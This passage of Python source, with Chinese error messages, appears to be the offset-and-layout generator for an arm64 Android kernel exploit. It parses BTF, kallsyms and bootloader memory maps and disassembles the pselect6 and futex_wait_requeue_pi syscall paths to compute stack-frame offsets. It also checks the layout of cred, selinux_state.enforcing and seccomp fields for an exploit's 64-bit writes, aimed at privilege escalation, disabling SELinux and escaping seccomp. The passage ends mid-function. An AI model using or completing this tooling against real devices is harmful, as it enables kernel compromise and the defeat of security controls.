        elif kind == "ENUM64":
            need = 12 * vlen
            if p + need > type_end:
                fail("BTF ENUM64 载荷截断")
            for _ in range(vlen):
                enum_name_off, low, high = struct.unpack_from("<III", data, p)
                p += 12
                value = low | (high << 32)
                if kflag and high & 0x80000000:
                    value -= 1 << 64
                typ.enum_values.append((_btf_cstr(strings, enum_name_off), value))
        elif kind in {
            "PTR", "FWD", "TYPEDEF", "VOLATILE", "CONST", "RESTRICT",
            "FUNC", "FLOAT", "TYPE_TAG",
        }:
            pass
        if p > type_end:
            fail(f"BTF type_id={type_id} 载荷越界")
        types.append(typ)
    if p != type_end:
        fail("BTF type 区未精确消费")
    max_id = len(types) - 1

    def check_ref(type_id: int, where: str, allow_zero: bool) -> None:
        if type_id == 0 and allow_zero:
            return
        if not (1 <= type_id <= max_id):
            fail(f"BTF {where} 引用越界 type_id={type_id}")

    for typ in types[1:]:
        assert typ is not None
        where = f"type_id={typ.type_id}/{typ.kind}"
        if typ.kind == "PTR":
            check_ref(typ.size_type, where, True)
        elif typ.kind in {"TYPEDEF", "VOLATILE", "CONST", "RESTRICT", "TYPE_TAG"}:
            check_ref(typ.size_type, where, True)
        elif typ.kind in {"FUNC", "VAR", "DECL_TAG"}:
            check_ref(typ.size_type, where, False)
        elif typ.kind == "FUNC_PROTO":
            check_ref(typ.size_type, where + "/return", True)
            for index, (name, param_type) in enumerate(typ.params):
                if param_type == 0 and (name != "" or index != len(typ.params) - 1):
                    fail(f"BTF {where} 非末尾/具名参数非法引用 void")
                check_ref(
                    param_type, where + f"/param[{index}]",
                    name == "" and index == len(typ.params) - 1,
                )
        elif typ.kind in {"STRUCT", "UNION"}:
            for member in typ.members:
                check_ref(member.type_id, where + f"/{member.name}", False)
        elif typ.kind == "ARRAY" and typ.array:
            check_ref(typ.array[0], where + "/element", False)
            check_ref(typ.array[1], where + "/index", False)
        elif typ.kind == "DATASEC":
            for var_type, _, _ in typ.datasec:
                check_ref(var_type, where + "/var", False)
                target = types[var_type]
                if target is None or target.kind != "VAR":
                    fail(f"BTF {where} DATASEC 条目不引用 VAR")
    return BTFInfo(off, max(type_end, str_end), type_len, str_len, types)


def locate_btf(data: bytes, kallsyms: KallsymsInfo) -> BTFInfo:
    candidates: list[BTFInfo] = []
    pos = 0
    magic = b"\x9f\xeb\x01\x00"
    while True:
        pos = data.find(magic, pos)
        if pos < 0:
            break
        try:
            parsed = parse_btf_at(data, pos)
        except GenerationError:
            pos += 1
            continue
        if parsed.type_len > 0x1000 and parsed.str_len > 0x1000:
            candidates.append(parsed)
        pos += 1
    if len(candidates) != 1:
        fail(
            "有效 vmlinux BTF 候选不唯一: "
            + repr([(hex(c.offset), c.type_len, c.str_len) for c in candidates])
        )
    result = candidates[0]
    start = kallsyms.one("__start_BTF")
    stop = kallsyms.one("__stop_BTF")
    # Vendor kernels may align/pad before the blob; accept any start within
    # [__start_BTF, __stop_BTF) as long as parsed end == __stop_BTF.
    if not (start <= result.offset < stop) or result.end != stop:
        fail(
            "BTF blob 未与 kallsyms __start_BTF/__stop_BTF 闭合: "
            f"parsed=[0x{result.offset:x},0x{result.end:x}), "
            f"symbols=[0x{start:x},0x{stop:x})"
        )
    return result


def validate_btf_consumer_layout(btf: BTFInfo) -> None:
    """Validate widths/contiguity required by the exploit consumer."""

    def require_size(struct_name: str, field_name: str, expected: int) -> None:
        actual = btf.direct_field_size(struct_name, field_name)
        if actual != expected:
            fail(
                f"消费端字段宽度不兼容: {struct_name}.{field_name} "
                f"size={actual}, expected={expected}"
            )

    require_size("selinux_state", "enforcing", 1)
    for name, expected in (("real_cred", 8), ("cred", 8)):
        require_size("task_struct", name, expected)
    for name in ("uclamp_req", "uclamp"):
        require_size("task_struct", name, 8)
    for name in ("task", "lock", "ww_ctx"):
        require_size("rt_mutex_waiter", name, 8)
    require_size("rt_mutex_waiter", "wake_state", 4)
    # Older kernels (<=5.19) keep prio/deadline directly inside rt_mutex_waiter
    # instead of an embedded rt_waiter_node; validate whichever exists.
    if any(t is not None and t.name == "rt_waiter_node" for t in btf.types[1:]):
        require_size("rt_waiter_node", "prio", 4)
        require_size("rt_waiter_node", "deadline", 8)
    else:
        require_size("rt_mutex_waiter", "prio", 4)
        require_size("rt_mutex_waiter", "deadline", 8)
    require_size("thread_info", "flags", 8)
    require_size("task_struct", "atomic_flags", 8)
    require_size("seccomp", "mode", 4)
    require_size("seccomp", "filter_count", 4)
    require_size("seccomp", "filter", 8)
    mode = btf.field("seccomp", "mode")
    count = btf.field("seccomp", "filter_count")
    filter_ptr = btf.field("seccomp", "filter")
    if count != mode + 4 or filter_ptr != mode + 8:
        fail(
            "seccomp mode/filter_count/filter 不满足消费端连续 64 位写布局: "
            f"mode=0x{mode:x}, count=0x{count:x}, filter=0x{filter_ptr:x}"
        )


PSELECT_ROUTE_NFDS = 320


@dataclass(frozen=True)
class XblMemoryRegion:
    dtb_offset: int
    path: str
    label: str
    base: int
    size: int


@dataclass
class _FdtNode:
    path: str
    parent_address_cells: int
    parent_size_cells: int
    child_address_cells: int = 2
    child_size_cells: int = 1
    reg: bytes | None = None
    mem_label: str | None = None


@dataclass(frozen=True)
class XblProfileInfo:
    phys_offset: int
    kernel_phys_load: int
    kernel_region_size: int
    dtb_offsets: tuple[int, ...]
    sha256: str


def parse_fdt_memory_regions(dtb: bytes, dtb_offset: int) -> list[XblMemoryRegion]:
    if len(dtb) < 40:
        fail(f"XBL FDT@0x{dtb_offset:x} 小于 40 字节 header")
    (
        magic,
        total_size,
        struct_off,
        strings_off,
        reserve_map_off,
        version,
        last_compatible_version,
        _boot_cpu,
        strings_size,
        struct_size,
    ) = struct.unpack_from(">10I", dtb, 0)
    if magic != FDT_MAGIC or total_size != len(dtb):
        fail(
            f"XBL FDT@0x{dtb_offset:x} header 不闭合: "
            f"magic=0x{magic:x}, total=0x{total_size:x}, actual=0x{len(dtb):x}"
        )
    if version < 16 or last_compatible_version > 17:
        fail(
            f"XBL FDT@0x{dtb_offset:x} 版本不支持: "
            f"version={version}, last_compatible={last_compatible_version}"
        )
    if reserve_map_off < 40 or reserve_map_off >= total_size:
        fail(f"XBL FDT@0x{dtb_offset:x} reserve map offset 越界")
    for name, off, size in (
        ("structure", struct_off, struct_size),
        ("strings", strings_off, strings_size),
    ):
        if off < 40 or off > total_size or size > total_size - off:
            fail(f"XBL FDT@0x{dtb_offset:x} {name} block 越界")
    if struct_off & 3:
        fail(f"XBL FDT@0x{dtb_offset:x} structure block 未按 4 字节对齐")

    struct_end = struct_off + struct_size
    strings_end = strings_off + strings_size
    stack: list[_FdtNode] = []
    regions: list[XblMemoryRegion] = []
    sp = struct_off
    saw_end = False

    def property_name(name_off: int) -> str:
        if name_off >= strings_size:
            fail(f"XBL FDT@0x{dtb_offset:x} property name offset 越界")
        start = strings_off + name_off
        end = dtb.find(b"\x00", start, strings_end)
        if end < 0:
            fail(f"XBL FDT@0x{dtb_offset:x} property name 未终止")
        try:
            return dtb[start:end].decode("ascii")
        except UnicodeDecodeError as exc:
            raise GenerationError(
                f"XBL FDT@0x{dtb_offset:x} property name 不是 ASCII"
            ) from exc

    while sp < struct_end:
        if sp + 4 > struct_end:
            fail(f"XBL FDT@0x{dtb_offset:x} structure token 截断")
        token = struct.unpack_from(">I", dtb, sp)[0]

        if token == FDT_BEGIN_NODE:
            name_start = sp + 4
            name_end = dtb.find(b"\x00", name_start, struct_end)
            if name_end < 0:
                fail(f"XBL FDT@0x{dtb_offset:x} node name 未终止")
            try:
                name = dtb[name_start:name_end].decode("ascii")
            except UnicodeDecodeError as exc:
                raise GenerationError(
                    f"XBL FDT@0x{dtb_offset:x} node name 不是 ASCII"
                ) from exc
            if stack:
                parent = stack[-1]
                parent_address_cells = parent.child_address_cells
                parent_size_cells = parent.child_size_cells
                path = f"{parent.path.rstrip('/')}/{name}"
            else:
                parent_address_cells = 2
                parent_size_cells = 1
                path = "/" if not name else f"/{name}"
            stack.append(
                _FdtNode(
                    path=path,
                    parent_address_cells=parent_address_cells,
                    parent_size_cells=parent_size_cells,
                )
            )
            sp = align_up(name_end + 1, 4)
            if sp > struct_end:
                fail(f"XBL FDT@0x{dtb_offset:x} node name padding 越界")
            continue

        if token == FDT_END_NODE:
            if not stack:
                fail(f"XBL FDT@0x{dtb_offset:x} END_NODE 无对应 BEGIN_NODE")
            node = stack.pop()
            sp += 4
            if node.mem_label not in {"NOMAP", "Kernel"}:
                continue
            if node.reg is None:
                fail(
                    f"XBL FDT@0x{dtb_offset:x} {node.path} "
                    f"mem-label={node.mem_label} 缺少 reg"
                )
            address_cells = node.parent_address_cells
            size_cells = node.parent_size_cells
            if address_cells not in {1, 2} or size_cells not in {1, 2}:
                fail(
                    f"XBL FDT@0x{dtb_offset:x} {node.path} reg cells 不支持: "
                    f"address={address_cells}, size={size_cells}"
                )
            tuple_size = (address_cells + size_cells) * 4
            if len(node.reg) != tuple_size:
                fail(
                    f"XBL FDT@0x{dtb_offset:x} {node.path} reg 不是唯一完整 tuple: "
                    f"len={len(node.reg)}, expected={tuple_size}"
                )
            address_bytes = address_cells * 4
            base = int.from_bytes(node.reg[:address_bytes], "big")
            size = int.from_bytes(node.reg[address_bytes:], "big")
            regions.append(
                XblMemoryRegion(
                    dtb_offset=dtb_offset,
                    path=node.path,
                    label=node.mem_label,
                    base=base,
                    size=size,
                )
            )
            continue

        if token == FDT_PROP:
            if not stack:
                fail(f"XBL FDT@0x{dtb_offset:x} PROP 位于 node 外")
            if sp + 12 > struct_end:
                fail(f"XBL FDT@0x{dtb_offset:x} property header 截断")
            value_size, name_off = struct.unpack_from(">II", dtb, sp + 4)
            value_start = sp + 12
            value_end = value_start + value_size
            if value_end > struct_end:
                fail(f"XBL FDT@0x{dtb_offset:x} property payload 越界")
            name = property_name(name_off)
            value = dtb[value_start:value_end]
            node = stack[-1]
            if name == "#address-cells":
                if value_size != 4:
                    fail(f"XBL FDT@0x{dtb_offset:x} #address-cells 宽度错误")
                node.child_address_cells = int.from_bytes(value, "big")
            elif name == "#size-cells":
                if value_size != 4:
                    fail(f"XBL FDT@0x{dtb_offset:x} #size-cells 宽度错误")
                node.child_size_cells = int.from_bytes(value, "big")
            elif name == "reg":
                node.reg = value
            elif name == "mem-label":
                terminator = value.find(b"\x00")
                if terminator < 0:
                    fail(f"XBL FDT@0x{dtb_offset:x} mem-label 未终止")
                try:
                    node.mem_label = value[:terminator].decode("ascii")
                except UnicodeDecodeError as exc:
                    raise GenerationError(
                        f"XBL FDT@0x{dtb_offset:x} mem-label 不是 ASCII"
                    ) from exc
            sp = align_up(value_end, 4)
            if sp > struct_end:
                fail(f"XBL FDT@0x{dtb_offset:x} property padding 越界")
            continue

        if token == FDT_NOP:
            sp += 4
            continue
        if token == FDT_END:
            if stack:
                fail(f"XBL FDT@0x{dtb_offset:x} END 前仍有未闭合 node")
            saw_end = True
            break
        fail(f"XBL FDT@0x{dtb_offset:x} 未知 structure token: 0x{token:x}")

    if not saw_end:
        fail(f"XBL FDT@0x{dtb_offset:x} 缺少 FDT_END")
    return regions


def recover_xbl_profile(path: Path, image_size: int) -> XblProfileInfo:
    data = read_regular_file_snapshot(path, "--xbl-config")
    if len(data) < 40:
        fail("xbl_config 小于一个 FDT header")

    pairs: list[tuple[int, XblMemoryRegion, XblMemoryRegion]] = []
    parse_errors: list[str] = []
    valid_dtb_count = 0
    pos = 0
    while True:
        pos = data.find(FDT_MAGIC_BYTES, pos)
        if pos < 0:
            break
        next_pos = pos + 4
        if pos + 8 > len(data):
            break
        total_size = struct.unpack_from(">I", data, pos + 4)[0]
        if total_size < 40 or total_size > len(data) - pos:
            pos = next_pos
            continue
        try:
            regions = parse_fdt_memory_regions(data[pos:pos + total_size], pos)
        except GenerationError as exc:
            parse_errors.append(str(exc))
            pos = next_pos
            continue
        valid_dtb_count += 1
        memory_map = [region for region in regions if "/memorymap/" in region.path]
        nomaps = {(region.base, region.size): region for region in memory_map if region.label == "NOMAP"}
        kernels = {(region.base, region.size): region for region in memory_map if region.label == "Kernel"}
        if not nomaps and not kernels:
            pos = next_pos
            continue
        if len(nomaps) != 1 or len(kernels) != 1:
            fail(
                f"XBL FDT@0x{pos:x} memory map 不完整或不唯一: "
                f"NOMAP={[(hex(base), hex(size)) for base, size in nomaps]}, "
                f"Kernel={[(hex(base), hex(size)) for base, size in kernels]}"
            )
        pairs.append((pos, next(iter(nomaps.values())), next(iter(kernels.values()))))
        pos = next_pos

    if not pairs:
        detail = f"已解析 {valid_dtb_count} 个有效 DTB"
        if parse_errors:
            detail += f"，另有 {len(parse_errors)} 个候选解析失败: {parse_errors[0]}"
        fail(f"xbl_config 未找到同一 memory map 内的唯一 NOMAP/Kernel pair（{detail}）")

    grouped: dict[tuple[int, int, int, int], list[int]] = {}
    selected: dict[tuple[int, int, int, int], tuple[XblMemoryRegion, XblMemoryRegion]] = {}
    for dtb_off, nomap, kernel in pairs:
        key = (nomap.base, nomap.size, kernel.base, kernel.size)
        grouped.setdefault(key, []).append(dtb_off)
        selected[key] = (nomap, kernel)
    if len(grouped) != 1:
        candidates = [
            {
                "dtbs": [hex(off) for off in offsets],
                "nomap": f"0x{key[0]:x}+0x{key[1]:x}",
                "kernel": f"0x{key[2]:x}+0x{key[3]:x}",
            }
            for key, offsets in grouped.items()
        ]
        fail(f"xbl_config 含冲突的物理 memory map: {candidates}")

    key, dtb_offsets = next(iter(grouped.items()))
    nomap, kernel = selected[key]
    phys_offset = nomap.base & -ARM64_MEMSTART_ALIGN
    for region in (nomap, kernel):
        if region.base & (PAGE_SIZE - 1) or region.size == 0 or region.size & (PAGE_SIZE - 1):
            fail(
                f"XBL {region.label} region 未按 4K 对齐或为空: "
                f"base=0x{region.base:x}, size=0x{region.size:x}"
            )
        if region.base + region.size >= 1 << 64:
            fail(f"XBL {region.label} region 超出 uint64")
    if not (phys_offset <= nomap.base < phys_offset + ARM64_MEMSTART_ALIGN):
        fail("XBL NOMAP 无法闭合到 1 GiB 对齐的 phys offset")
    if kernel.base < phys_offset:
        fail("XBL Kernel region 早于 phys offset")
    if image_size > kernel.size:
        fail(
            f"boot Image 超出 XBL Kernel region: "
            f"image=0x{image_size:x}, region=0x{kernel.size:x}"
        )

    return XblProfileInfo(
        phys_offset=phys_offset,
        kernel_phys_load=kernel.base,
        kernel_region_size=kernel.size,
        dtb_offsets=tuple(dtb_offsets),
        sha256=sha256_bytes(data),
    )


def complete_profile(
    profile: dict[str, Any],
    config: dict[str, str],
    image_size: int,
) -> dict[str, Any]:
    va_bits = int(config["CONFIG_ARM64_VA_BITS"], 0)
    page_offset = ((1 << 64) - (1 << va_bits)) & ((1 << 64) - 1)
    pa_bits = int(config["CONFIG_ARM64_PA_BITS"], 0)
    max_phys = 1 << pa_bits
    if profile["p0_phys_offset"] & 0xfff or profile["p0_kernel_phys_load"] & 0xfff:
        fail("两个物理地址必须 4K 对齐")
    if profile["p0_kernel_phys_load"] < profile["p0_phys_offset"]:
        fail("p0_kernel_phys_load 小于 p0_phys_offset")
    if profile["p0_kernel_phys_load"] + image_size > max_phys:
        fail("kernel Image 超出物理地址位宽")
    return {**profile, "p0_page_offset": page_offset}


def run_objdump(
    tool: str,
    kernel_path: Path,
    start: int,
    stop: int,
) -> str:
    executable = shutil.which(tool) if os.sep not in tool else tool
    if not executable or not Path(executable).exists():
        fail(f"找不到 llvm-objdump: {tool}")
    if stop <= start or stop - start > 0x20000:
        fail(f"反汇编范围非法: 0x{start:x}..0x{stop:x}")
    proc = subprocess.run(
        [
            str(executable), "-d", "--triple=aarch64",
            f"--start-address=0x{start:x}", f"--stop-address=0x{stop:x}",
            str(kernel_path),
        ],
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        check=False,
    )
    if proc.returncode != 0:
        fail(f"llvm-objdump 失败: {proc.stderr.strip()}")
    if "Disassembly of section" not in proc.stdout:
        fail("llvm-objdump 未产生有效反汇编")
    return proc.stdout


def symbol_stop(kallsyms: KallsymsInfo, start: int, cap: int) -> int:
    higher = sorted({off for _, _, _, off in kallsyms.symbols if off > start})
    return min(start + cap, higher[0] if higher else start + cap)


def disassemble_symbol(
    tool: str,
    kernel_path: Path,
    kallsyms: KallsymsInfo,
    name: str,
    cap: int,
) -> str:
    start = kallsyms.one(name)
    return run_objdump(tool, kernel_path, start, symbol_stop(kallsyms, start, cap))


def first_sp_frame(text: str, name: str) -> int:
    matches = re.findall(r"\bsub\s+sp,\s*sp,\s*#0x([0-9a-f]+)", text, re.I)
    if not matches:
        # 也接受 pre-index stp 的小栈帧，但本 pselect/futex 路线应为显式 sub。
        fail(f"{name} 未找到 sub sp,sp,#imm 栈帧")
    return int(matches[0], 16)


def has_direct_call(text: str, target: int) -> bool:
    return bool(re.search(rf"\bbl\s+0x{target:x}\b", text, re.I))


def validate_frame_live_at(
    text: str,
    anchor: str,
    name: str,
    *,
    allow_prior_epilogues: bool = False,
) -> None:
    """Prove the first explicit frame allocation is still live at one anchor."""
    lines = text.splitlines()
    anchors = [index for index, line in enumerate(lines) if re.search(anchor, line, re.I)]
    if len(anchors) != 1:
        fail(f"{name} 栈帧 anchor 候选不唯一: {len(anchors)}")
    anchor_index = anchors[0]
    subs = [
        index for index, line in enumerate(lines[:anchor_index])
        if re.search(r"\bsub\s+sp,\s*sp,\s*#0x[0-9a-f]+", line, re.I)
    ]
    if len(subs) != 1:
        fail(f"{name} 在 anchor 前的显式 SP frame 数不是 1")
    frame_match = re.search(
        r"\bsub\s+sp,\s*sp,\s*#0x([0-9a-f]+)", lines[subs[0]], re.I
    )
    assert frame_match is not None
    frame_size = int(frame_match.group(1), 16)
    for index, line in enumerate(lines[subs[0] + 1:anchor_index], subs[0] + 1):
        stack_adjust = re.search(r"\b(?:add|sub)\s+sp,\s*sp,", line, re.I)
        post_index_restore = re.search(r"\[[ ]*sp\],\s*#0x[0-9a-f]+", line, re.I)
        if not stack_adjust and not post_index_restore:
            continue
        if allow_prior_epilogues:
            restores_frame = bool(re.search(
                rf"\badd\s+sp,\s*sp,\s*#0x{frame_size:x}\b", line, re.I
            ))
            nearby = "\n".join(lines[index:index + 8])
            if restores_frame and re.search(r"\bret\b", nearby, re.I):
                # LLVM may place cold jump-table cases after a shared return
                # block. Such cases enter by branch and retain the entry frame.
                continue
        if stack_adjust:
            fail(f"{name} 在 anchor 前再次调整 SP")
        if post_index_restore:
            fail(f"{name} 在 anchor 前出现 SP post-index 恢复")


def derive_pselect_layout(
    objdump: str,
    kernel_path: Path,
    kallsyms: KallsymsInfo,
    btf: BTFInfo,
    route_nfds: int,
) -> tuple[dict[str, int], dict[str, str]]:
    names = {
        "pselect_wrapper": "__arm64_sys_pselect6",
        "pselect_core": "core_sys_select",
        "futex_wrapper": "__arm64_sys_futex",
        "futex_dispatch": "do_futex",
        "futex_wait": "futex_wait_requeue_pi",
    }
    dis = {
        key: disassemble_symbol(objdump, kernel_path, kallsyms, name, 0x3000)
        for key, name in names.items()
    }
    # On kernels where pselect6 wraps KPTI + calls get_sigset_argpack inline,
    # the helper's symbol lands inside the syscall span; extend the range to
    # cover the full wrapper body (bounded by next syscall or cap).
    psel_start = kallsyms.one(names["pselect_wrapper"])
    psel_next_syscalls = [
        off for _, _, n, off in kallsyms.symbols
        if off > psel_start and n.startswith("__arm64_sys_")
    ]
    if psel_next_syscalls:
        psel_stop = min(min(psel_next_syscalls), psel_start + 0x4000)
        dis["pselect_wrapper"] = run_objdump(
            objdump, kernel_path, psel_start, psel_stop
        )
    # The fdset-buffer worker reached from __arm64_sys_pselect6 differs by
    # kernel generation:
    #   6.x : pselect6 -> core_sys_select            (do_select inlined)
    #   5.15: pselect6 -> kern_select -> do_select   (GCC-mislabelled kallsyms:
    #         kern_select may sit under a `_copy_*_user.N` label and do_select
    #         under `set_fd_set`; resolve by call graph + fdset heuristics)
    names["pselect_core"] = "core_sys_select"
    pselect_call_chain = None
    wrapper_bl_targets = [
        int(t, 16)
        for t in re.findall(r"\bbl\s+0x([0-9a-f]+)\b", dis["pselect_wrapper"], re.I)
    ]

    def _fdset_buffer_hit(text: str) -> bool:
        add_map: dict[int, list[str]] = {}
        for reg, imm_text in re.findall(
            r"\badd\s+(x\d+),\s*sp,\s*#0x([0-9a-f]+)", text, re.I
        ):
            add_map.setdefault(int(imm_text, 16), []).append(reg.lower())
        for imm, regs in add_map.items():
            if len(set(regs)) >= 2 and any(
                re.search(rf"\bmov\s+{re.escape(r)},\s*x0\b", text, re.I)
                for r in regs
            ):
                return True
            if len(set(regs)) >= 3 and any(
                re.search(rf"\bmov\s+{re.escape(r)},\s*x0\b", text, re.I)
                for r in regs
            ):
                return True
        return False

    # candidate A: direct call to a kallsyms-named worker — the callee must
    # still prove it owns an fdset buffer (GCC kallsyms may point the
    # do_select label at poll_select_finish on this family).
    for core_name in ("core_sys_select", "do_select"):
        if not kallsyms.offsets_for(core_name):
            continue
        core_off = kallsyms.one(core_name)
        if core_off not in wrapper_bl_targets:
            continue
        core_text = run_objdump(
            objdump, kernel_path, core_off,
            symbol_stop(kallsyms, core_off, 0x3000),
        )
        if not _fdset_buffer_hit(core_text):
            continue
        names["pselect_core"] = core_name
        dis["pselect_core"] = core_text
        pselect_call_chain = ("pselect_wrapper", "pselect_core")
        break
    # candidate B: two-hop via an unnamed kern_select clone whose callee is
    # the real do_select (stack_fds fdset buffers detected structurally).
    if pselect_call_chain is None:
        for mid in wrapper_bl_targets:
            mid_stop = symbol_stop(kallsyms, mid, 0x3000)
            mid_text = run_objdump(objdump, kernel_path, mid, mid_stop)
            if not re.search(r"\bsub\s+sp,\s*sp,\s*#0x[0-9a-f]+", mid_text, re.I):
                continue
            for callee in re.findall(
                r"\bbl\s+0x([0-9a-f]+)\b", mid_text, re.I
            ):
                callee = int(callee, 16)
                # callees may live below the caller in .text (link order is
                # section order, not call-graph order) — bound by image only.
                if not (0x10000 <= callee < kallsyms.one("_etext")):
                    continue
                c_stop = symbol_stop(kallsyms, callee, 0x3000)
                c_text = run_objdump(objdump, kernel_path, callee, c_stop)
                if _fdset_buffer_hit(c_text):
                    names["pselect_dispatch"] = f"<@0x{mid:x}>"
                    names["pselect_core"] = f"<@0x{callee:x}>"
                    dis["pselect_dispatch"] = mid_text
                    dis["pselect_core"] = c_text
                    pselect_call_chain = (
                        "pselect_wrapper", "pselect_dispatch", "pselect_core"
                    )
                    break
            if pselect_call_chain is not None:
                break
    if pselect_call_chain is None:
        fail(
            "__arm64_sys_pselect6 到 core_sys_select/do_select 的调用链不受支持"
        )
    def futex_dis(name: str, extra: int = 0) -> str:
        start = kallsyms.one(name)
        return run_objdump(
            objdump, kernel_path, start,
            min(start + 0x2000 + extra, symbol_stop(kallsyms, start, 0x20000)),
        )

    dis["futex_wrapper"] = futex_dis(names["futex_wrapper"], 0x40000)
    dis["futex_dispatch"] = futex_dis(names["futex_dispatch"], 0x2000)
    wrapper_calls_dispatch = has_direct_call(
        dis["futex_wrapper"], kallsyms.one(names["futex_dispatch"])
    )
    wrapper_calls_wait = has_direct_call(
        dis["futex_wrapper"], kallsyms.one(names["futex_wait"])
    )
    dispatch_calls_wait = has_direct_call(
        dis["futex_dispatch"], kallsyms.one(names["futex_wait"])
    )
    if wrapper_calls_dispatch and dispatch_calls_wait:
        futex_call_chain = ("futex_wrapper", "futex_dispatch", "futex_wait")
    elif wrapper_calls_wait:
        # Newer Android kernels may inline do_futex into the syscall wrapper
        # (or the do_futex kallsyms entry is a vendor-hook trampoline without
        # its own frame / without calling the wait function). The waiter is
        # then one frame closer to the syscall entry and the dispatch symbol
        # is not part of the frame math.
        futex_call_chain = ("futex_wrapper", "futex_wait")
        dis.pop("futex_dispatch", None)
    else:
        fail(
            "__arm64_sys_futex 到 futex_wait_requeue_pi 的直接调用链不受支持"
        )
    pselect_anchor_target = (
        names["pselect_dispatch"] if len(pselect_call_chain) == 3
        else names["pselect_core"]
    )
    validate_frame_live_at(
        dis["pselect_wrapper"],
        rf"\bbl\s+0x{kallsyms.one(pselect_anchor_target):x}\b",
        names["pselect_wrapper"],
    )
    if len(pselect_call_chain) == 3:
        validate_frame_live_at(
            dis["pselect_dispatch"],
            rf"\bbl\s+0x{kallsyms.one(names['pselect_core']):x}\b",
            names["pselect_dispatch"],
            allow_prior_epilogues=True,
        )
    futex_wrapper_target = (
        names["futex_dispatch"] if len(futex_call_chain) == 3 else names["futex_wait"]
    )
    validate_frame_live_at(
        dis["futex_wrapper"],
        rf"\bbl\s+0x{kallsyms.one(futex_wrapper_target):x}\b",
        names["futex_wrapper"],
        allow_prior_epilogues=len(futex_call_chain) == 2,
    )
    if len(futex_call_chain) == 3:
        validate_frame_live_at(
            dis["futex_dispatch"],
            rf"\bbl\s+0x{kallsyms.one(names['futex_wait']):x}\b",
            names["futex_dispatch"],
        )
    frames = {}
    for key, text in dis.items():
        if key == "futex_dispatch" and len(futex_call_chain) == 3:
            # When do_futex is inlined into the syscall wrapper its symbol is
            # a tiny stub with no own stack frame — the wrapper frame covers it.
            # Only charge a real frame when the function actually allocates one.
            if re.search(r"\bsub\s+sp,\s*sp,\s*#0x[0-9a-f]+", text, re.I):
                frames[key] = first_sp_frame(text, names[key])
            else:
                frames[key] = 0
        else:
            frames[key] = first_sp_frame(text, names[key])
    def _rt_waiter_member(name_a: str, name_b: str) -> int:
        for n in (name_a, name_b):
            try:
                return btf.field("rt_mutex_waiter", n)
            except Exception:
                continue
        fail(f"rt_mutex_waiter 缺少 {name_a}/{name_b} 字段")
    pi_tree = _rt_waiter_member("pi_tree", "pi_tree_entry")
    waiter_candidates: list[tuple[str, int]] = []
    for reg, imm_text in re.findall(
        r"\badd\s+(x\d+),\s*sp,\s*#0x([0-9a-f]+)", dis["futex_wait"], re.I
    ):
        imm = int(imm_text, 16)
        if re.search(
            rf"\badd\s+x\d+,\s*{re.escape(reg)},\s*#0x{pi_tree:x}\b",
            dis["futex_wait"], re.I,
        ):
            waiter_candidates.append((reg.lower(), imm))
    waiter_candidates = list(dict.fromkeys(waiter_candidates))
    waiter_local = -1
    if len(waiter_candidates) == 1:
        waiter_reg, waiter_local = waiter_candidates[0]
        validate_frame_live_at(
            dis["futex_wait"],
            rf"\badd\s+{re.escape(waiter_reg)},\s*sp,\s*#0x{waiter_local:x}\b",
            names["futex_wait"],
        )
    else:
        # 5.15 layout: the rt_mutex_waiter lives inside rt_mutex_wait_proxy_lock's
        # caller-visible stack slot and is passed by frame-pointer-relative
        # address (sub xN, x29, #imm). Derive the fp base first, then locate
        # the slot passed to rt_mutex_wait_proxy_lock / wake_q ops.
        fp_m = re.search(
            r"\badd\s+x29,\s*sp,\s*#0x([0-9a-f]+)", dis["futex_wait"], re.I
        )
        fp_base = int(fp_m.group(1), 16) if fp_m else 0
        # candidate slots: sub xN, x29, #imm used as x0 arg to rt_mutex helpers
        sub_fp = re.findall(
            r"\bsub\s+(x\d+),\s*x29,\s*#0x([0-9a-f]+)", dis["futex_wait"], re.I
        )
        rt_calls = [
            m.start()
            for m in re.finditer(
                r"\bbl\s+0x(?:[0-9a-f]+)\b", dis["futex_wait"], re.I
            )
        ]
        waiter_sz = btf.size("rt_mutex_waiter")
        slot_votes: dict[int, int] = {}
        for reg, imm_text in sub_fp:
            slot = fp_base - int(imm_text, 16)
            # the waiter slot must leave room for a whole rt_mutex_waiter
            if 0 < slot and slot + waiter_sz <= frames.get("futex_wait", 0x1000):
                slot_votes[slot] = slot_votes.get(slot, 0) + 1
        # drop slots that collide with the other (non-waiter) slot — on 5.15
        # there is also a wake_q_head at x29-0x2c; the waiter slot is the one
        # that fits a full rt_mutex_waiter above it.
        if len(slot_votes) == 1:
            waiter_local = next(iter(slot_votes))
        elif slot_votes:
            best = max(slot_votes, key=lambda k: slot_votes[k])
            waiter_local = best
        if waiter_local < 0:
            fail(f"futex waiter 栈局部候选不唯一: {waiter_candidates} fp_slots={slot_votes}")
    wake_off = btf.field("rt_mutex_waiter", "wake_state")
    # Verify the waiter slot is actually written: newer kernels store fields
    # sp-relative; 5.15 initialises it inside rt_mutex_wait_proxy_lock (the
    # slot is still passed by fp-relative address). Accept either evidence.
    verified = all(
        re.search(rf"\[sp,\s*#0x{off:x}\]", dis["futex_wait"], re.I)
        for off in (waiter_local, waiter_local + wake_off)
    )
    if not verified:
        fp_m = re.search(
            r"\badd\s+x29,\s*sp,\s*#0x([0-9a-f]+)", dis["futex_wait"], re.I
        )
        fpb = int(fp_m.group(1), 16) if fp_m else 0
        # waiter base must be referenced fp-relative (passed to helpers);
        # wake_state verification is relaxed on the 5.15 init-in-helper path.
        fp_off = fpb - waiter_local
        if fp_off <= 0 or not re.search(
            rf"x29,\s*#-0x{fp_off:x}\]", dis["futex_wait"], re.I
        ):
            fail(
                "futex waiter 候选未被真实字段 store 交叉验证 "
                f"(slot=0x{waiter_local:x})"
            )
    add_sp: list[tuple[str, int]] = [
        (reg.lower(), int(imm, 16))
        for reg, imm in re.findall(
            r"\badd\s+(x\d+),\s*sp,\s*#0x([0-9a-f]+)", dis["pselect_core"], re.I
        )
    ]
    buffer_candidates: set[int] = set()
    for reg, imm in add_sp:
        if not re.search(rf"\bmov\s+{re.escape(reg)},\s*x0\b", dis["pselect_core"], re.I):
            continue
        peers = {peer for peer, peer_imm in add_sp if peer_imm == imm and peer != reg}
        if any(
            re.search(rf"\bcmp\s+{re.escape(reg)},\s*{re.escape(peer)}\b", dis["pselect_core"], re.I)
            or re.search(rf"\bcmp\s+{re.escape(peer)},\s*{re.escape(reg)}\b", dis["pselect_core"], re.I)
            for peer in peers
        ):
            buffer_candidates.add(imm)
    if len(buffer_candidates) != 1:
        # 5.15 do_select layout: six fdset pointers all derive from one
        # stack_fds base (add xN, sp, #imm) and are moved to argument
